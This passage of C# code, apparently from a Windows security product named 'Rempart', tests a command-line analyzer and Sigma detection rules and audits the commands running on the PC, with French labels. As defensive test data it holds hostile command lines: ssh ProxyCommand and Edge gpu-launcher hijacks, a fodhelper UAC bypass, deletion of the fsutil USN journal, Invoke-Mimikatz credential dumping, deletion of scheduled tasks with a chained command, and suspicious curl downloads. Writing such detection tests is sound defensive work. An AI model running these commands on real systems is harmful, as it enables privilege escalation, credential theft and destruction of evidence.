        B("SSH détourné", Sys + @"OpenSSH\ssh.exe", S("ssh.exe -o Proxy", "Command=\"power", "shell -c calc\" ."));
        L(Sys + @"OpenSSH\ssh.exe", "ssh.exe utilisateur@serveur.exemple");
        N("tunnel SSH inversé", Sys + @"OpenSSH\ssh.exe", "ssh.exe -R 8080:localhost:80 utilisateur@serveur.exemple");
        B("navigateur détourné", @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", S("msedge.exe --disable-gpu-sandbox --gpu-", "launcher=\"cmd /c a\""));
        L(@"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "msedge.exe --type=renderer --lang=fr", @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe");
        B("enregistreur d'actions caché", "psr.exe", S("psr.exe /start /output ", pub, "a.zip /gui 0"));
        L("psr.exe", "psr.exe", explorer);
        B("journal des fichiers effacé", "fsutil.exe", S("fsutil usn delete", "journal /d c:"));
        L("fsutil.exe", "fsutil volume diskfree c:");
        N("console invisible", "conhost.exe", S("conhost.exe --head", "less ", pub, "a.exe"));
        L("conhost.exe", @"\??\C:\WINDOWS\system32\conhost.exe 0xffffffff -ForceV1");
        L("conhost.exe", @"C:\WINDOWS\system32\conhost.exe --headless --width 120 --height 30 --signal 0x5c4 --server 0x5b8", @"C:\Program Files\App\app.exe");
        B("service qui parle à un canal nommé", cmd, S("cmd.exe /c ec", "ho b6a1458f396 > ", @"\\.\pi", @"pe\334485"), Sys + "services.exe");
        L("cmd.exe", @"cmd.exe /c ""C:\Program Files\App\verifier.cmd""", Sys + "services.exe");
        B("terminal ouvert par un programme élevé sans demande", cmd, "cmd.exe /c whoami", Sys + "fodhelper.exe");
        B("flux caché (terminal)", cmd, S("cmd /c more < ", pub, "photo.jpg:suite", ".txt"), explorer);
        L(cmd, "cmd /c ping serveur:8080 > resultat.txt", explorer);

        // Outil de développement signé Microsoft : tranquille chez lui, question dès qu'il est rangé là où un virus sait écrire.
        int Weigh(string image, string command, string? original = null) => CommandLineAnalyzer.Analyze(engine.Rules, image, command, cmd).Score;
        int brought = Weigh(pub + "cdb.exe", S("cdb.exe -pd -c", "f ", pub, "a.wds -o notepad.exe")), home = Weigh(@"C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\cdb.exe", "cdb.exe -z vidage.dmp");
        truth("Outil signé apporté dans un dossier ordinaire : la question est posée", brought is >= 50 && home < 50, $"apporté {brought}, chez lui {home}");

        // Règles Sigma
        var sigma = Rempart.Core.Engine.Sigma.SigmaEngine.Default;
        truth("Règles Sigma chargées", sigma is { Count: > 1000 }, $"{sigma?.Count ?? 0} règle(s), version {sigma?.Version.Split('\n')[0]}");
        if (sigma is null)
        {
            return;
        }

        var loud = Rempart.Core.Engine.Sigma.SigmaEngine.Conclude(sigma.Launch(Sys + "whoami.exe", "whoami /all", @"C:\inetpub\w3wp.exe", null, _ => null));
        truth("Sigma : reconnaissance lancée par un serveur web", loud is { Score: >= 20 and < 80 } && loud.Description.Contains("Sigma", StringComparison.Ordinal), loud?.Description ?? "rien");
        var quiet = sigma.Launch(Sys + "notepad.exe", @"notepad.exe C:\Users\a\Documents\liste.txt", explorer, explorer, _ => null);
        truth("Sigma : ouvrir un texte ne déclenche rien", quiet.Count == 0, string.Join(", ", quiet.Select(r => r.Title)));
        // Labo du 24/12 : l'installateur de Windows Update qui remplace ses propres rappels passait pour un saboteur.
        string wow = @"C:\Windows\SysWOW64\schtasks.exe", updates = S(@"Microsoft\Windows\Windows", @"Update\"), installer = Sys + "msiexec.exe";
        int Erase(string task, string end = " -F") => sigma.Launch(wow, wow + " -delete -tn " + updates + task + end, installer, null, _ => null).Count(r => r.Technique.StartsWith("T1489", StringComparison.Ordinal));
        truth("Sigma : Windows Update remplace ses rappels", Erase(@"RUXIM\RUXIMDisplay") == 0 && Erase(@"RUXIM\RUXIMSync") == 0, "aucune remarque");
        truth("Contre-épreuve : les vraies tâches de Windows Update restent défendues", Erase("Scheduled Start") > 0 && Erase(@"RUXIM\..\Scheduled Start") > 0 &&
              Erase(@"RUXIM\RUXIMSync", " -F & schtasks -delete -tn " + updates + "Scheduled") > 0, "effacement, chemin déguisé et commande ajoutée derrière : vus");
        // 27/12/2026 : curl mis en pause et privé d'Internet parce que l'adresse d'une image finissait la commande.
        string site = S("https", "://www.exemple.org/images/"), curl = Sys + "curl.exe", publicFolder = S(@"C:\Users\", @"Public\");
        int Fetch(string line)
        {
            int own = CommandLineAnalyzer.Analyze(engine.Rules, curl, line, cmd).Score;
            var known = Rempart.Core.Engine.Sigma.SigmaEngine.Conclude(sigma.Launch(curl, line, cmd, null, _ => null));
            return known is null ? own : Math.Min(100, own + Rempart.Core.Engine.Sigma.SigmaEngine.Contribution(known, own));
        }

        var honest = new[]
        {
            "curl.exe -s -o nul -w %{http_code} " + site + "logo.png", "curl -sSLo nul " + site + "logo.png", "curl -s -o /dev/null -m 20 " + site + "notes.txt",
            "curl -O " + site + "logo.png", "curl -L -o logo.png " + site + "logo.png", "curl --silent --location --output img/photo.jpg " + site + "photo.jpg",
            @"curl -sSLo C:\Site\images\logo.png " + site + "logo.png"
        };
        var paused = honest.Where(l => Fetch(l) >= 50).ToList();
        truth("curl : une image ordinaire ne met rien en pause", paused.Count == 0, paused.Count == 0 ? $"{honest.Length} commandes, au plus {honest.Max(Fetch)}" : string.Join(" ; ", paused));
        var shady = new[]
        {
            "curl -L -o " + publicFolder + "logo.png " + site + "logo.png", S("curl -o ", "%temp%\\logo.png ") + site + "logo.png",
            "curl -o C:/Users/a/AppData/Local/Temp/logo.png " + site + "logo.png", "curl -o a.exe " + site + "logo.png", "curl -O " + site + "logo.vbs",
            "curl -o logo.png " + site.Replace("https", "http") + "logo.png", "curl -k -O " + site + "logo.png", "curl -s " + site + "logo.png",
            "curl -o logo.png https" + "://203.0.113.7/logo.png", "curl -s -o nul -w %output{C:\\a.exe} " + site + "logo.png",
            "curl -s -o nul " + site + "a.png -o b.png " + site + "b.png", "curl -K reglages.txt -o nul " + site + "logo.png",
            "curl -H @entetes.txt -O " + site + "logo.png", "curl -O " + site + "logo.png?id=1.png", "curl -O https" + "://nom:mot@www.exemple.org/logo.png"
        };
        var missed = shady.Where(l => !sigma.Launch(curl, l, cmd, null, _ => null).Exists(r => r is { Level: 2, Technique: "T1105" })).ToList();
        truth("Contre-épreuve : curl vers un dossier suspect, un faux nom ou une adresse douteuse", missed.Count == 0,
            missed.Count == 0 ? $"{shady.Length} commandes, la règle garde tout son poids" : string.Join(" ; ", missed));
        var partial = sigma.Launch("notepad.exe", "", null, null, _ => null);
        truth("Sigma : sans chemin complet, aucune règle ne parle", partial.Count == 0, $"{partial.Count} règle(s)");
        var script = sigma.Script(S("$a = Invoke-Mimi", "katz -DumpCreds"));
        truth("Sigma : outil d'attaque nommé dans un script", script.Count > 0 && script[0].Author.Length > 0, script.FirstOrDefault()?.Title ?? "rien");
        truth("Sigma : script ordinaire laissé tranquille", sigma.Script("Get-ChildItem C:\\Logs | Where-Object Length -gt 1MB | Sort-Object Length").Count == 0, "liste de fichiers");
        int cap = Rempart.Core.Engine.Sigma.SigmaEngine.Contribution(new ThreatFinding("CMD.SIGMA", "x", ThreatCategory.Heuristic, 75, "x"), 0);
        truth("Sigma : une règle seule ne bloque jamais", cap < 80, $"au plus {cap} points");
        truth("Fil de l'attaque : technique connue rangée à son étape",
            Rempart.Core.Engine.Story.StoryStages.Of("CMD.SIGMA Rempart:Technique/T1003.001", ThreatCategory.Heuristic) == Rempart.Core.Engine.Story.AttackStage.Credentials &&
            Rempart.Core.Engine.Story.StoryStages.Of("CMD.SIGMA Rempart:Technique/T1490", ThreatCategory.Heuristic) == Rempart.Core.Engine.Story.AttackStage.Impact, "vol de mots de passe, destruction");
    }

    /// <summary>
    /// Audit « lignes de commande » : juge toutes les commandes réelles de ce PC (programmes en cours, démarrages, tâches,
    /// services) pour vérifier l'absence de faux positifs. Lecture seule.
    /// </summary>
    public static int CommandAudit(ScanEngine engine)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var options = new ScanOptions();
        var commands = new List<(string Origin, string Image, string Command, string? Parent)>();
        var processes = Native.ProcessNative.Snapshot();
        var images = processes.ToDictionary(p => p.Pid, p => Native.ProcessNative.GetImagePath(p.Pid));
        foreach (var p in processes)
        {
            if (images[p.Pid] is { } image && Native.ProcessNative.GetCommandLine(p.Pid) is { Length: > 0 } line)
            {
                commands.Add(("en cours", image, line, images.GetValueOrDefault(p.ParentPid)));
            }
        }

        foreach (var change in Shields.PersistenceShield.CurrentEntries())
        {
            if (change.NewData is { Length: > 3 } data)
            {
                commands.Add(("démarrage", ImageOf(data), data, null));
            }
        }

        using (var services = Microsoft.Win32.Registry.LocalMachine.OpenSubKey(@"SYSTEM\CurrentControlSet\Services"))
        {
            foreach (string name in services?.GetSubKeyNames() ?? Array.Empty<string>())
            {
                using var key = services!.OpenSubKey(name);
                if (key?.GetValue("ImagePath") is string path && path.Length > 3)
                {
                    commands.Add(("service " + name, ImageOf(path), path, Sys + "services.exe"));
                }
            }
        }

        int noted = 0, suspicious = 0, blocked = 0;
        foreach (var (origin, image, command, parent) in commands.DistinctBy(c => (c.Image, c.Command)))
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, command, parent);
            var known = Rempart.Core.Engine.Sigma.SigmaEngine.Conclude(Rempart.Core.Engine.Sigma.SigmaEngine.Default?.Launch(image, command, parent, null) ?? new());
            if (known is not null)
            {
                a.Score = Math.Min(100, a.Score + Rempart.Core.Engine.Sigma.SigmaEngine.Contribution(known, a.Score));
                a.Findings.Add(known);
            }

            if (a.ToolFinding is null && a.Score < options.SuspiciousThreshold && known is not { Score: >= 25 })
            {
                continue;
            }

            string level = a.Score >= options.MaliciousThreshold ? "BLOQUÉ" : a.Score >= options.SuspiciousThreshold ? "SUSPECT" : "noté";
            _ = level switch { "BLOQUÉ" => blocked++, "SUSPECT" => suspicious++, _ => noted++ };
            Console.WriteLine($"[{level,-7}] {a.Score,3}  ({origin}) {(command.Length > 160 ? command[..160] + "…" : command)}");
            foreach (var f in a.Findings)
            {
                Console.WriteLine($"               · {f}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{commands.Count} commande(s) examinée(s) : {noted} notée(s), {suspicious} suspecte(s), {blocked} qui serai(en)t bloquée(s).");
        return blocked + suspicious > 0 ? 1 : 0;
    }

    private static string ImageOf(string command)
    {
        var parts = ToolAbuse.Split(Environment.ExpandEnvironmentVariables(command));
        return parts.Count > 0 ? parts[0] : command;
    }
}
